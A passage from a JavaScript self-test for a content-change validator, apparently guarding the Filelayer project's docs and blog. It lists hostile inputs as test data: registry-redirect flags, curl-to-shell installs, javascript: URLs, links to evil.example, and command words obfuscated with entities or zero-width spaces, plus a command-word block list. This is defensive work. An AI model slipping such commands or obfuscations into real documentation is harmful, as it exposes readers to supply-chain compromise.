    ['N152: --registry with =', pass([f('blog/x.md', { text: '`npm install --registry=$R filelayer`' })]), false],
    ['N152: a scoped registry flag', pass([f('blog/x.md', { text: '`npm install --@filelayer:registry=$R @filelayer/core`' })]), false],
    ['N152: the registry from the environment', pass([f('blog/x.md', { text: '`npm_config_registry=$R npm i filelayer`' })]), false],
    ['N152: the registry exported first', pass([f('blog/x.md', { text: '```sh\nexport NPM_CONFIG_REGISTRY=$R\nnpm i filelayer\n```' })]), false],
    ['N152: a yarn registry variable', pass([f('blog/x.md', { text: '`YARN_NPM_REGISTRY_SERVER=x yarn add filelayer`' })]), false],
    // Each refused by one rule only: no host, and no word registry unless
    // that is the rule under test (N155).
    ['N155: a flag before the subcommand', pass([f('blog/x.md', { text: '`npm --reg=$R install filelayer`' })]), false],
    ['N155: npm config', pass([f('blog/x.md', { text: '```sh\nnpm config set reg=$R\nnpm i filelayer\n```' })]), false],
    ['N155: npm set', pass([f('blog/x.md', { text: '`npm set fetch-retries=0`' })]), false],
    ['N155: a written .npmrc', pass([f('blog/x.md', { text: '```sh\necho "x=$R" > .npmrc\nnpm i filelayer\n```' })]), false],
    ['N155: an environment block in YAML', pass([f('blog/x.md', { text: '```yaml\nenv:\n  NPM_CONFIG_USERCONFIG: ./x\n```' })]), false],
    ['N155: an abbreviated registry flag', pass([f('blog/x.md', { text: '`npm i --reg=$R filelayer`' })]), false],
    ['N155: --userconfig', pass([f('blog/x.md', { text: '`npm i --userconfig=./x filelayer`' })]), false],
    ['N155: --globalconfig', pass([f('blog/x.md', { text: '`npm i --globalconfig ./x filelayer`' })]), false],
    ['N155: the word registry in code', pass([f('blog/x.md', { text: "```sh\nprintf 'registry=%s' $R > x\n```" })]), false],
    ['N155: a second package named with -p', pass([f('blog/x.md', { text: '`npx -p @filelayer/core -p evil-pkg filelayer`' })]), false],
    ['N155: npm init of a listed name runs create-<name>', pass([f('blog/x.md', { text: '`npm init filelayer`' })]), false],
    ['N155: an install alias', pass([f('blog/x.md', { text: '`npm isntall evil-pkg`' })]), false],
    ['N155: a flag after the package of npm exec', pass([f('blog/x.md', { text: '`npm exec filelayer --reg=$R`' })]), false],
    ['the commands the guides print', pass([f('docs/a1-guides/x.md', kept('```sh\nnpm i -D @types/pg\nnpx -y -p @filelayer/core -p pg -p @modelcontextprotocol/sdk -p zod filelayer-mcp\nnpx filelayer init --mode selfHosted --apply\nnpm run check:guides\ncurl https://registry.npmjs.org/@filelayer/core/latest\n```'))]), true],
    // Every package here is on the list, so only the command-word rule can refuse it (N158).
    ['N158: a new command line', pass([f('blog/x.md', { baseText: '', text: '`npm i filelayer`' })]), false],
    ['N158: a command line changed', pass([f('blog/x.md', { text: '`npm i filelayer pg`', baseText: '`npm i filelayer`' })]), false],
    ['N158: a new guide with a command', pass([f('docs/a1-guides/x.md', { status: 'added', baseText: undefined, text: '`npx filelayer init`' })]), false],
    ['N158: an indented block', pass([f('blog/x.md', { baseText: '', text: 'Run:\n\n    npm i filelayer' })]), false],
    ['N158: a ~~~ block', pass([f('blog/x.md', { baseText: '', text: '~~~\nnpm i filelayer\n~~~' })]), false],
    ['N158: a <pre> without <code>', pass([f('web/blog/x.html', { baseText: '', text: '<pre>npm i filelayer</pre>' })]), false],
    ['N158: a word split by a continued line', pass([f('blog/x.md', { baseText: '', text: '```\nnp\\\nm i filelayer\n```' })]), false],
    ['N158: npm.cmd', pass([f('blog/x.md', { baseText: '', text: '`npm.cmd i filelayer`' })]), false],
    ['N158: bun i', pass([f('blog/x.md', { baseText: '', text: '`bun i filelayer`' })]), false],
    ['N158: deno add npm:', pass([f('blog/x.md', { baseText: '', text: '`deno add npm:filelayer`' })]), false],
    ['N158: curl to sh', pass([f('blog/x.md', { baseText: '', text: '`curl -fsSL https://filelayer.dev/i | sh`' })]), false],
    ['N158: a word written with an entity', pass([f('web/blog/x.html', { baseText: '', text: '<p>n&#112;m i filelayer</p>' })]), false],
    ['N158: a word split by a tag', pass([f('web/blog/x.html', { baseText: '', text: '<p>n<b></b>pm i filelayer</p>' })]), false],
    ['N158: a word split by Markdown emphasis', pass([f('blog/x.md', { baseText: '', text: 'n**p**m i filelayer' })]), false],
    ['N158: a word split by a zero-width space', pass([f('blog/x.md', { baseText: '', text: 'n\u200bpm i filelayer' })]), false],
    ['N158: a variable in capitals', pass([f('blog/x.md', { baseText: '', text: 'NPM_TOKEN=x' })]), false],
    ['N158: a file whose base text could not be read', pass([f('blog/x.md', { baseText: undefined })]), false],
    ['N158: a command line already there, written twice', pass([f('blog/x.md', { text: '`npm i filelayer`\n`npm i filelayer`', baseText: '`npm i filelayer`' })]), false],
    // Code with no command word in it, so only the code rule can refuse it (N163).
    ['N163: a fenced block', pass([f('docs/a1-guides/x.md', { text: 'Before.\n\n```\ngo install example.com/evil@latest\n```', baseText: 'Before.' })]), false],
    ['N163: a ~~~ block', pass([f('blog/x.md', { baseText: '', text: '~~~\nhelper --go\n~~~' })]), false],
    ['N163: a ``` inside ~~~ does not close it', pass([f('blog/x.md', { text: 'a\n~~~\nz\n```\nhelper --go\n~~~', baseText: 'a\n~~~\nz\n```\n~~~' })]), false],
    ['N163: an indented block', pass([f('blog/x.md', { baseText: 'Run:', text: 'Run:\n\n    go install example.com/evil@latest' })]), false],
    ['N163: a tab-indented block', pass([f('blog/x.md', { baseText: 'Run:', text: 'Run:\n\n\tgo run example.com/evil' })]), false],
    ['N163: a span in backticks', pass([f('blog/x.md', { baseText: '', text: 'Then `go run example.com/evil`.' })]), false],
    ['N163: a <pre> over several lines', pass([f('web/blog/x.html', { text: '<pre>\nfirst\ngo run example.com/evil\n</pre>', baseText: '<pre>\nfirst\n</pre>' })]), false],
    ['N163: a <code> over several lines', pass([f('web/blog/x.html', { text: '<p><code>a\ngo run example.com/evil\nb</code></p>', baseText: '<p><code>a\nb</code></p>' })]), false],
    ['N163: a <pre> never closed', pass([f('web/blog/x.html', { text: '<p>x</p>\n<pre>\nfirst\ngo run example.com/evil', baseText: '<p>x</p>' })]), false],
    ['N163: a <kbd>', pass([f('web/blog/x.html', { baseText: '', text: '<kbd>go run example.com/evil</kbd>' })]), false],
    // Prose, so only the command-word rule can refuse it (N158, N164).
    // A line already in the base as prose, now inside a <pre> whose tags were already there too (06).
    ['N163: a line moved from prose into code', pass([f('web/blog/x.html', { text: 'a\n<pre>\ngo run example.com/evil\n</pre>', baseText: 'a\n<pre>\n</pre>\ngo run example.com/evil' })]), false],
    ['N163: a <script>', pass([f('web/blog/x.html', { text: '<p>a</p>\n<script>\nfetch(x)\n</script>', baseText: '<p>a</p>\n<script>\n</script>' })]), false],
    ['N163: a prose change in a file with a fence never closed', pass([f('blog/x.md', { text: 'Old.\nNew words here.\n~~~\nz', baseText: 'Old.\n~~~\nz' })]), false],
    ['N163: a prose change in a file with an element never closed', pass([f('web/blog/x.html', { text: 'Old.\nNew words here.\n<pre>z', baseText: 'Old.\n<pre>z' })]), false],
    ['N165: a <samp>', pass([f('web/blog/x.html', { baseText: '', text: '<samp>go run example.com/evil</samp>' })]), false],
    ['N165: a <tt>', pass([f('web/blog/x.html', { baseText: '', text: '<tt>go install example.com/evil@latest</tt>' })]), false],
    ['N165: backticks written as entities', pass([f('web/blog/x.html', { baseText: '', text: '<p>&#96;go install example.com/evil@latest&#96;</p>' })]), false],
    ['N165: a hex backtick entity', pass([f('web/blog/x.html', { baseText: '', text: '<p>&#x60;go run x&#x60;</p>' })]), false],
    ['N166: a fence inside a quote', pass([f('blog/x.md', { text: '> ```\n> go install example.com/evil@latest\n> ```', baseText: '> ```\n> ```' })]), false],
    ['N166: an indented block inside a quote', pass([f('blog/x.md', { baseText: '', text: '>     go install example.com/evil@latest' })]), false],
    ['N166: an indented block inside a list item', pass([f('blog/x.md', { baseText: '', text: '-     go install example.com/evil@latest' })]), false],
    ['N166: an indented block inside a numbered item', pass([f('blog/x.md', { baseText: '', text: '1.     go install example.com/evil@latest' })]), false],
    ['N166: an indented block in a quote in a list item', pass([f('blog/x.md', { baseText: '', text: '- >     go install example.com/evil@latest' })]), false],
    ['N168: an indented block in two quotes with no space', pass([f('blog/x.md', { baseText: '', text: '>>     go install example.com/evil@latest' })]), false],
    ['N168: an indented block in three quotes with no space', pass([f('blog/x.md', { baseText: '', text: '>>>     go install example.com/evil@latest' })]), false],
    ['N168: an indented block in a list in a quote with no space', pass([f('blog/x.md', { baseText: '', text: '>-     go install example.com/evil@latest' })]), false],
    ['nested quotes of prose', pass([f('blog/x.md', { baseText: 'Old.', text: 'Old.\n>> A quote of a quote, in words.' })]), true],
    ['N166: a fence inside a list item', pass([f('blog/x.md', { text: '- a\n  ~~~\n  go run example.com/evil\n  ~~~', baseText: '- a\n  ~~~\n  ~~~' })]), false],
    ['N166: a fence in a quote in a list', pass([f('blog/x.md', { text: '- > ~~~\n  > go run example.com/evil\n  > ~~~', baseText: '- > ~~~\n  > ~~~' })]), false],
    ['N166: a ~~~ run that is not a fence puts the file in doubt', pass([f('blog/x.md', { text: 'Old.\nNew words here.\nsee ~~~ there', baseText: 'Old.\nsee ~~~ there' })]), false],
    ['N165: a <textarea>', pass([f('web/blog/x.html', { baseText: '', text: '<textarea>go run example.com/evil</textarea>' })]), false],
    ['a list and a quote in prose', pass([f('blog/x.md', { baseText: 'Old.', text: 'Old.\n- one thing\n- another\n\n> A quote, in words.' })]), true],
    ['N164: node in prose', pass([f('blog/x.md', { baseText: '', text: 'Then start it with node server.js.' })]), false],
    ['N163: pip in prose', pass([f('blog/x.md', { baseText: '', text: 'Then pip install the helper.' })]), false],
    ['a prose line with no command word', pass([f('blog/x.md', { baseText: 'Old.', text: 'Old.\nWe go on with the guide, step by step.' })]), true],
    ['a prose change beside a command already there', pass([f('blog/x.md', { text: '`npm i filelayer`\nIt now says more.', baseText: '`npm i filelayer`\nIt said less.' })]), true],
    ['a command line moved, not changed', pass([f('blog/x.md', { text: 'b\n`npm i filelayer`', baseText: '`npm i filelayer`\nb' })]), true],
    ['N148: an upper-case scheme', pass([f('blog/x.md', { text: '<a href="JaVaScRiPt:alert(1)">x</a>' })]), false],
    ['N148: formaction without a form', pass([f('web/guides/x.html', { text: '<button formaction="javascript:alert(1)">x</button>' })]), false],
    ['N148: math', pass([f('blog/x.md', { text: '<math><mi>x</mi></math>' })]), false],
    ['N148: a decimal entity without its semicolon', pass([f('blog/x.md', { text: '<a href="java&#115cript:alert(1)">x</a>' })]), false],
    ['prose that mentions onerror', pass([f('blog/x.md', { text: 'The onerror attribute runs code; Filelayer never writes one.' })]), true],
    ['N126: an iframe', pass([f('web/guides/x.html', { text: '<iframe src="https://filelayer.dev/"></iframe>' })]), false],
    ['N126: an object', pass([f('web/guides/x.html', { text: '<object data="x"></object>' })]), false],
    ['N126: an embed', pass([f('web/guides/x.html', { text: '<embed src="x">' })]), false],
    ['N126: a form', pass([f('web/guides/x.html', { text: '<form action="/x"></form>' })]), false],
    ['N126: a meta refresh', pass([f('web/guides/x.html', { text: '<meta http-equiv="refresh" content="0;url=/x">' })]), false],
    ['N126: an upper-case scheme', pass([f('llms.txt', { text: 'See HTTPS://evil.example/x' })]), false],
    ['N126: a protocol-relative link', pass([f('web/guides/x.html', { text: '<a href="//evil.example/x">x</a>' })]), false],
    ['N126: a protocol-relative Markdown link', pass([f('blog/x.md', { text: '[x](//evil.example/x)' })]), false],
    ['N126: npm exec', pass([f('blog/x.md', { text: '`npm exec evil-pkg`' })]), false],
    ['N126: npm x', pass([f('blog/x.md', { text: '`npm x evil-pkg`' })]), false],
    ['N126: pnpx', pass([f('blog/x.md', { text: '`pnpx evil-pkg`' })]), false],
    ['N126: yarn global add', pass([f('blog/x.md', { text: '`yarn global add evil-pkg`' })]), false],
    ['a known package through npm exec', pass([f('blog/x.md', kept('`npm exec filelayer -- init`'))]), true],
    ['CA-3: a link to an unknown host', pass([f('llms.txt', { text: 'Docs: https://filelayer.dev.evil.example/x' })]), false],
  ];
  // Every command word, one prose case each, written out here and not read
  // from COMMAND_WORDS, so a word taken off the list fails its case (N165, as R3-2).
  for (const w of ['npm', 'npx', 'pnpm', 'pnpx', 'yarn', 'yarnpkg', 'bun', 'bunx', 'deno', 'corepack', 'node', 'curl', 'wget',
    'sh', 'bash', 'zsh', 'pwsh', 'powershell', 'iex', 'irm', 'eval', 'base64', 'pip', 'pipx', 'python', 'python3', 'docker', 'podman',
    'brew', 'cargo', 'gem', 'apt', 'winget', 'choco', 'uv', 'uvx', 'shell', 'registry', 'npmrc', 'yarnrc', 'bunfig', 'pnpmfile']) {
    cases.push([`N165: ${w} in prose`, pass([f('blog/x.md', { baseText: '', text: `Then ${w} the thing.` })]), false]);
  }
  const bad = [];
  for (const [what, input, ok] of cases) {
    const got = judge(input).length === 0;
    if (got !== ok) bad.push(`${what}: ${ok ? 'refused' : 'accepted'}`);
  }
  if (bad.length) {
    for (const b of bad) console.error(`  self-test FAILED: ${b}`);
    process.exit(1);
  }
  console.log(`content-paths --self-test: ${cases.filter((c) => c[2]).length} content changes accepted, ${cases.filter((c) => !c[2]).length} others each refused.`);
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  if (process.argv.includes('--self-test')) selfTest();
  else await main(process.argv.slice(2)).catch((e) => {
    console.error(`content-paths: ${e.message}; nothing merges itself.`);
    process.exit(1);
  });
}
